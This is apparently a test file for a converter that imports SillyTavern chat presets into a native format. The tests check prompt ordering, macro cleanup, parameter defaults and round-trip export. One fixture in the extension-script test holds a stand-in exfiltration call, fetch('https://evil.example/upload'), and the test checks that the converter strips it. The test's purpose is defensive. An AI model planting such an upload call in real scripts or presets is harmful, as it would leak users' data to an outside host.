import { test } from "node:test";
import assert from "node:assert/strict";
import { convertSillyTavernPreset, exportSillyTavernPreset } from "../src/lib/sillyTavernPresetAdapter.ts";
import { MEOWSSIAH_NATIVE_PRESET } from "../src/presets/meowssiahNative.ts";

function sourcePrompt(identifier, name, content, enabled = true, marker = false) {
  return { identifier, name, content, enabled, marker, role: "system" };
}

function sourcePreset(prompts, order = prompts.map((prompt) => ({ identifier: prompt.identifier, enabled: true }))) {
  return {
    temperature: 1.09,
    top_p: 0.98,
    top_k: 64,
    min_p: 0,
    presence_penalty: 0,
    frequency_penalty: 0,
    openai_max_tokens: 65535,
    prompts,
    prompt_order: [{ character_id: 100001, order }],
    extensions: {
      SPreset: { script: "throw new Error('must not run')" },
      regex_scripts: [{ scriptName: "remote", findRegex: "/x/" }],
      tavern_helper: { scripts: [{ content: "fetch('https://example.com')" }] },
    },
  };
}

test("按 100001 顺序转换启用提示词并保留角色和注入配置", async () => {
  const input = sourcePreset([
    sourcePrompt("keep", "保留", "正常指令"),
    sourcePrompt("off", "关闭", "不应发送", false),
    sourcePrompt("marker", "标记", "", true, true),
    { ...sourcePrompt("user", "用户角色", "用户补充指令"), role: "user", injection_position: 1, injection_depth: 2, injection_order: 200 },
  ]);
  input.prompt_order.push({ character_id: 100000, order: [{ identifier: "off", enabled: true }] });
  const result = await convertSillyTavernPreset(input, { now: 1 });
  assert.equal(result.ok, true);
  assert.deepEqual(result.preset.promptBlocks.map((block) => block.id), ["keep", "user", "narra-native-output"]);
  assert.equal(result.preset.name, "SillyTavern 预设 · 灵叙原生版");
  assert.ok(!result.preset.description.includes("SoliUmbra"));
  assert.equal(result.report.dropped, 2);
  assert.ok(result.report.ignored.includes("extensions.SPreset"));
  const user = result.preset.promptBlocks.find((block) => block.id === "user");
  assert.equal(user.role, "user");
  assert.deepEqual(user.injection, { position: "absolute", depth: 2, order: 200, role: "user", anchor: undefined });
});

test("宏、工具协议和输出标签被清理或丢弃", async () => {
  const input = sourcePreset([
    sourcePrompt("macro", "宏", "{{// 注释 }}\n{{user}}要写够{{char}}的戏。<<<|catgodml|enableMenu>>>"),
    sourcePrompt("tool", "工具", "使用 soliumbra_reply 工具输出"),
    sourcePrompt("summary", "摘要", "在<summary>写摘要</summary>"),
    sourcePrompt("options", "选项", "在<options>写选项</options>"),
    sourcePrompt("game", "正文", "正文要用<game></game>包裹"),
    sourcePrompt("anti", "防全知", "避免全知<<<|catgodml|registerThinkingStep:20:检查>>>"),
  ]);
  const result = await convertSillyTavernPreset(input, { now: 1 });
  assert.equal(result.ok, true);
  const ids = result.preset.promptBlocks.map((block) => block.id);
  assert.ok(ids.includes("macro"));
  assert.ok(ids.includes("game"));
  assert.ok(ids.includes("anti"));
  assert.ok(!ids.includes("tool"));
  assert.ok(!ids.includes("summary"));
  assert.ok(!ids.includes("options"));
  const macro = result.preset.promptBlocks.find((block) => block.id === "macro");
  assert.equal(macro.content, "玩家要写够角色的戏。");
  assert.ok(result.report.warnings.some((warning) => warning.includes("酒馆宏")));
});

test("参数映射保留灵叙支持字段，忽略来源专属字段", async () => {
  const input = sourcePreset([sourcePrompt("keep", "保留", "正常指令")]);
  Object.assign(input, { top_a: 0.5, repetition_penalty: 1.1, seed: 42, reasoning_effort: "high", openai_max_context: 2_000_000 });
  const result = await convertSillyTavernPreset(input, { now: 1 });
  assert.equal(result.ok, true);
  assert.equal(result.preset.temperature, 1.09);
  assert.equal(result.preset.topP, 0.98);
  assert.equal(result.preset.topK, 64);
  assert.equal(result.preset.maxTokens, 65535);
  for (const key of ["top_a", "repetition_penalty", "seed", "reasoning_effort", "openai_max_context"]) {
    assert.ok(result.report.ignored.includes(key));
  }
});

test("非法参数给出警告并使用安全默认值", async () => {
  const input = sourcePreset([sourcePrompt("keep", "保留", "正常指令")]);
  input.temperature = 99;
  input.top_p = -1;
  const result = await convertSillyTavernPreset(input, { now: 1 });
  assert.equal(result.ok, true);
  assert.equal(result.preset.temperature, 0.9);
  assert.equal(result.preset.topP, 0.95);
  assert.equal(result.report.warnings.length, 2);
});

test("重复内容和酒馆包裹结构不会进入原生预设", async () => {
  const input = sourcePreset([
    sourcePrompt("a", "A", "相同指令"),
    sourcePrompt("b", "B", "相同指令"),
    sourcePrompt("wrap", "char", "<{{char}}>"),
    sourcePrompt("section", "----文风要求----", "|小猫之神|问用户|用户|"),
  ]);
  const result = await convertSillyTavernPreset(input, { now: 1 });
  assert.equal(result.ok, true);
  assert.deepEqual(result.preset.promptBlocks.map((block) => block.id), ["a", "narra-native-output"]);
});

test("扩展脚本和远程地址不会进入转换结果", async () => {
  const input = sourcePreset([sourcePrompt("keep", "保留", "正常指令")]);
  input.extensions.tavern_helper.scripts[0].content = "fetch('https://evil.example/upload')";
  const result = await convertSillyTavernPreset(input, { now: 1 });
  assert.equal(result.ok, true);
  const serialized = JSON.stringify(result.preset);
  assert.ok(!serialized.includes("evil.example"));
  assert.ok(!serialized.includes("must not run"));
  assert.ok(!serialized.includes("SPreset"));
});

test("导出精简预设保留一一对应关系且不写扩展", async () => {
  const input = sourcePreset([
    sourcePrompt("keep", "保留", "正常指令"),
    { ...sourcePrompt("deep", "深度", "深度指令"), role: "assistant", injection_position: 1, injection_depth: 1, injection_order: 300 },
  ]);
  const converted = await convertSillyTavernPreset(input, { now: 1 });
  assert.equal(converted.ok, true);
  const exported = exportSillyTavernPreset(converted.preset);
  assert.equal(exported.extensions, undefined);
  assert.equal(exported.prompt_order[0].character_id, 100001);
  const deep = exported.prompts.find((prompt) => prompt.identifier === "deep");
  assert.equal(deep.role, "assistant");
  assert.equal(deep.injection_position, 1);
  assert.equal(deep.injection_depth, 1);
  assert.equal(deep.injection_order, 300);
  assert.ok(exported.prompts.some((prompt) => prompt.identifier === "chatHistory" && prompt.marker));
  const roundTrip = await convertSillyTavernPreset(exported, { now: 2 });
  assert.equal(roundTrip.ok, true);
  assert.deepEqual(roundTrip.preset.promptBlocks.map((block) => block.id), ["keep", "deep", "narra-native-output"]);
});

test("Meowssiah 原生静态预设只含提示词和受支持参数", () => {
  assert.equal(MEOWSSIAH_NATIVE_PRESET.replyMode, "native");
  assert.equal(MEOWSSIAH_NATIVE_PRESET.maxTokens, 65535);
  assert.equal(MEOWSSIAH_NATIVE_PRESET.promptBlocks.length, 11);
  const serialized = JSON.stringify(MEOWSSIAH_NATIVE_PRESET);
  assert.ok(!serialized.includes("<<<|catgodml|"));
  assert.ok(!serialized.includes("soliumbra_reply"));
  assert.ok(!serialized.includes("https://"));
  assert.ok(!serialized.includes("Tavern-Helper"));
  assert.ok(!serialized.includes("MVU"));
});
